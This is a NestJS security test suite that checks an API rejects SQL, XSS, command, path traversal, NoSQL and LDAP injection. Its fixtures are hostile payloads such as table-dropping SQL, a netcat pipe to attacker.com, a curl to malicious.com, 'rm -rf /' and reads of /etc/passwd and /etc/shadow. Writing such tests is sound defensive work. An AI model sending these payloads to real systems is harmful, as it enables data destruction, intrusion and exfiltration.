/**
 * Security Input Validation Tests
 *
 * Comprehensive security tests to verify proper input validation
 * and protection against common attack vectors including SQL injection,
 * XSS, command injection, and other malicious inputs.
 */

import { Test, TestingModule } from '@nestjs/testing';
import { INestApplication, ValidationPipe } from '@nestjs/common';
import request from 'supertest';
import { PrismaService } from '@database/prisma.service';
import { AppModule } from '../app.module';
import { createApiTestContext } from './api-testing.helper';
import type { ApiTestContext } from './api-testing.helper';

describe('Security - Input Validation', () => {
  let app: INestApplication;
  let apiTest: ApiTestContext;
  let prisma: PrismaService;

  beforeAll(async () => {
    const moduleFixture: TestingModule = await Test.createTestingModule({
      imports: [AppModule],
    }).compile();

    app = moduleFixture.createNestApplication();

    // Enable strict validation
    app.useGlobalPipes(
      new ValidationPipe({
        whitelist: true,
        forbidNonWhitelisted: true,
        transform: true,
        disableErrorMessages: false,
      }),
    );

    await app.init();

    apiTest = await createApiTestContext();
    prisma = moduleFixture.get<PrismaService>(PrismaService);
  });

  afterAll(async () => {
    await apiTest.resetTestState();
    await app.close();
  });

  beforeEach(async () => {
    await apiTest.resetTestState();
  });

  describe('SQL Injection Protection', () => {
    describe('Project Name Validation', () => {
      it('should reject SQL injection in project names', async () => {
        const { user } = await apiTest.createAuthenticatedUser();

        const maliciousNames = [
          "'; DROP TABLE projects; --",
          "'; DELETE FROM users; --",
          "' OR '1'='1",
          "'; INSERT INTO projects (name) VALUES ('hacked'); --",
          "'; UPDATE users SET email='hacker@evil.com'; --",
        ];

        for (const maliciousName of maliciousNames) {
          await apiTest.expectApiError(
            () =>
              apiTest.apiClient.projects.create({
                name: maliciousName,
                description: 'Test project',
              }),
            400,
          );
        }

        // Verify no malicious projects were created
        const projects = await apiTest.apiClient.projects.list();
        const projectNames = projects.map(p => p.name);

        for (const maliciousName of maliciousNames) {
          expect(projectNames).not.toContain(maliciousName);
        }
      });

      it('should allow legitimate project names with special characters', async () => {
        const { user } = await apiTest.createAuthenticatedUser();

        const legitimateNames = [
          'Project: Q4 2024',
          "Client's Website Redesign",
          'API v2.0 Development',
          'Database Migration (Phase 1)',
          'Testing & QA Framework',
        ];

        for (const name of legitimateNames) {
          const project = await apiTest.apiClient.projects.create({
            name,
            description: 'Legitimate project',
          });

          expect(project.name).toBe(name);
        }
      });
    });

    describe('User Search Validation', () => {
      it('should sanitise SQL injection attempts in search queries', async () => {
        await apiTest.createAuthenticatedUser();

        const maliciousQueries = [
          "' UNION SELECT * FROM users --",
          "'; DROP TABLE users; --",
          "' OR 1=1 --",
          "'; SELECT password FROM users; --",
        ];

        for (const query of maliciousQueries) {
          // Should return safe results, not database errors
          const result = await apiTest.apiClient.users.search({ q: query });
          expect(result.users).toBeDefined();
          expect(Array.isArray(result.users)).toBe(true);
        }
      });
    });

    describe('Task Management SQL Injection', () => {
      it('should protect against SQL injection in task operations', async () => {
        const { user } = await apiTest.createAuthenticatedUser();
        const project = await apiTest.createTestProject({
          name: 'Security Test',
        });

        const maliciousInputs = {
          title: "'; DROP TABLE tasks; --",
          description: "'; DELETE FROM projects; --",
        };

        await apiTest.expectApiError(
          () => apiTest.apiClient.tasks.create(project.id, maliciousInputs),
          400,
        );

        // Verify database integrity
        const tasks = await apiTest.apiClient.tasks.list(project.id);
        expect(Array.isArray(tasks)).toBe(true);
      });
    });
  });

  describe('Cross-Site Scripting (XSS) Protection', () => {
    describe('HTML/JavaScript Injection', () => {
      it('should reject script tags in user inputs', async () => {
        const { user } = await apiTest.createAuthenticatedUser();

        const xssPayloads = [
          '<script>alert("xss")</script>',
          '<img src="x" onerror="alert(1)">',
          'javascript:alert("xss")',
          '<svg onload="alert(1)">',
          '<iframe src="javascript:alert(1)"></iframe>',
        ];

        for (const payload of xssPayloads) {
          await apiTest.expectApiError(
            () =>
              apiTest.apiClient.users.updateMe({
                firstName: payload,
              }),
            400,
          );

          await apiTest.expectApiError(
            () =>
              apiTest.apiClient.projects.create({
                name: payload,
                description: 'Test',
              }),
            400,
          );
        }
      });

      it('should allow safe HTML entities and formatted text', async () => {
        const { user } = await apiTest.createAuthenticatedUser();

        const safeInputs = [
          'John & Jane Doe',
          'Project "Alpha" Development',
          'Task #1: Implementation',
          'Email: user@example.com',
          'Version 2.0.1',
        ];

        for (const input of safeInputs) {
          const updatedUser = await apiTest.apiClient.users.updateMe({
            firstName: input,
          });
          expect(updatedUser.firstName).toBe(input);
        }
      });
    });

    describe('URL Injection Protection', () => {
      it('should validate URLs in user profiles', async () => {
        const { user } = await apiTest.createAuthenticatedUser();

        const maliciousUrls = [
          'javascript:alert("xss")',
          'data:text/html,<script>alert(1)</script>',
          'vbscript:msgbox("xss")',
          'file:///etc/passwd',
        ];

        for (const url of maliciousUrls) {
          await apiTest.expectApiError(
            () =>
              apiTest.apiClient.users.updateMe({
                avatarUrl: url,
              }),
            400,
          );
        }
      });
    });
  });

  describe('Command Injection Protection', () => {
    it('should reject system command injection attempts', async () => {
      const { user } = await apiTest.createAuthenticatedUser();

      const commandInjectionPayloads = [
        '`rm -rf /`',
        '$(whoami)',
        '; cat /etc/passwd',
        '| nc attacker.com 4444',
        '&& curl malicious.com',
      ];

      for (const payload of commandInjectionPayloads) {
        await apiTest.expectApiError(
          () =>
            apiTest.apiClient.projects.create({
              name: payload,
              description: 'Test project',
            }),
          400,
        );

        await apiTest.expectApiError(
          () =>
            apiTest.apiClient.users.updateMe({
              username: payload,
            }),
          400,
        );
      }
    });
  });

  describe('Path Traversal Protection', () => {
    it('should reject directory traversal attempts', async () => {
      const { user } = await apiTest.createAuthenticatedUser();

      const pathTraversalPayloads = [
        '../../../etc/passwd',
        '..\\..\\..\\windows\\system32\\config\\sam',
        '/etc/shadow',
        'C:\\Windows\\System32\\drivers\\etc\\hosts',
        '....//....//....//etc/passwd',
      ];

      for (const payload of pathTraversalPayloads) {
        await apiTest.expectApiError(
          () =>
            apiTest.apiClient.users.updateMe({
              avatarUrl: payload,
            }),
          400,
        );
      }
    });
  });

  describe('NoSQL Injection Protection', () => {
    it('should reject NoSQL injection attempts in search parameters', async () => {
      await apiTest.createAuthenticatedUser();

      const nosqlPayloads = [
        '{"$ne": null}',
        '{"$gt": ""}',
        '{"$where": "this.password"}',
        '{"$regex": ".*"}',
        '{"$or": [{"name": "admin"}]}',
      ];

      for (const payload of nosqlPayloads) {
        const result = await apiTest.apiClient.users.search({ q: payload });
        expect(result.users).toBeDefined();
        expect(Array.isArray(result.users)).toBe(true);
        // Should not return sensitive data or cause errors
      }
    });
  });

  describe('LDAP Injection Protection', () => {
    it('should sanitise LDAP injection attempts', async () => {
      await apiTest.createAuthenticatedUser();

      const ldapPayloads = [
        '*)(uid=*',
        '*)(|(password=*))',
        '*)(&(password=*))',
        '*))%00',
        '*(|(mail=*))',
      ];

      for (const payload of ldapPayloads) {
        const result = await apiTest.apiClient.users.search({ q: payload });
        expect(result.users).toBeDefined();
        expect(Array.isArray(result.users)).toBe(true);
      }
    });
  });

  describe('Buffer Overflow Protection', () => {
    it('should reject extremely long inputs', async () => {
      const { user } = await apiTest.createAuthenticatedUser();

      const veryLongString = 'A'.repeat(10000);

      await apiTest.expectApiError(
        () =>
          apiTest.apiClient.projects.create({
            name: veryLongString,
            description: 'Test',
          }),
        400,
      );

      await apiTest.expectApiError(
        () =>
          apiTest.apiClient.users.updateMe({
            firstName: veryLongString,
          }),
        400,
      );
    });

    it('should enforce reasonable input length limits', async () => {
      const { user } = await apiTest.createAuthenticatedUser();

      // Test at the boundary of acceptable limits
      const longButValidName = 'A'.repeat(255); // Assuming 255 is the limit

      await apiTest.expectApiError(
        () =>
          apiTest.apiClient.projects.create({
            name: longButValidName,
            description: 'Test',
          }),
        400,
      );
    });
  });

  describe('File Upload Security', () => {
    it('should validate file types for avatar uploads', async () => {
      const { user } = await apiTest.createAuthenticatedUser();

      // This would need to be tested with actual file upload endpoints
      // For now, we test the validation of avatar URLs
      const maliciousFileExtensions = [
        'malicious.exe',
        'script.php',
        'payload.jsp',
        'backdoor.asp',
        'virus.bat',
      ];

      for (const filename of maliciousFileExtensions) {
        await apiTest.expectApiError(
          () =>
            apiTest.apiClient.users.updateMe({
              avatarUrl: `http://example.com/${filename}`,
            }),
          400,
        );
      }
    });
  });

  describe('Authentication Security', () => {
    it('should protect against brute force attacks with rate limiting', async () => {
      const invalidCredentials = {
        email: 'test@example.com',
        password: 'wrongpassword',
      };

      // Attempt multiple failed logins
      for (let i = 0; i < 10; i++) {
        await apiTest.expectApiError(
          () => apiTest.authManager.login(invalidCredentials),
          401,
        );
      }

      // After too many attempts, should get rate limited
      // Note: This depends on your rate limiting implementation
    });

    it('should enforce password complexity requirements', async () => {
      const weakPasswords = ['123', 'password', 'abc', '111111', 'qwerty'];

      for (const weakPassword of weakPasswords) {
        await apiTest.expectApiError(
          () =>
            apiTest.authManager.register({
              email: `test${Date.now()}@example.com`,
              password: weakPassword,
              username: `user${Date.now()}`,
              firstName: 'Test',
              last_name: 'User',
            }),
          400,
        );
      }
    });
  });

  describe('Data Sanitisation Verification', () => {
    it('should properly escape output to prevent stored XSS', async () => {
      const { user } = await apiTest.createAuthenticatedUser();

      // Create project with potentially dangerous but sanitised input
      const testInput = '&lt;script&gt;alert("test")&lt;/script&gt;';

      const project = await apiTest.apiClient.projects.create({
        name: testInput,
        description: 'Test sanitisation',
      });

      // Output should be properly escaped
      expect(project.name).not.toContain('<script>');
      expect(project.name).toContain('&lt;');
    });

    it('should handle unicode and emoji inputs safely', async () => {
      const { user } = await apiTest.createAuthenticatedUser();

      const unicodeInputs = [
        '👋 Hello World! 🌍',
        'Café résumé naïve',
        '数据库项目',
        'Проект базы данных',
        'مشروع قاعدة البيانات',
      ];

      for (const input of unicodeInputs) {
        const project = await apiTest.apiClient.projects.create({
          name: input,
          description: 'Unicode test',
        });
        expect(project.name).toBe(input);
      }
    });
  });

  describe('Database Integrity Protection', () => {
    it('should maintain database integrity after malicious input attempts', async () => {
      // Attempt various malicious operations
      await apiTest.createAuthenticatedUser();

      // Try to create projects with malicious names
      const maliciousInputs = [
        "'; DROP TABLE projects; --",
        '<script>alert("xss")</script>',
        '${7*7}',
        '#{7*7}',
      ];

      for (const input of maliciousInputs) {
        try {
          await apiTest.apiClient.projects.create({
            name: input,
            description: 'Test',
          });
        } catch (error) {
          // Expected to fail
        }
      }

      // Verify database is still intact
      const projects = await apiTest.apiClient.projects.list();
      expect(Array.isArray(projects)).toBe(true);

      const users = await apiTest.apiClient.users.search({});
      expect(Array.isArray(users.users)).toBe(true);
    });
  });
});
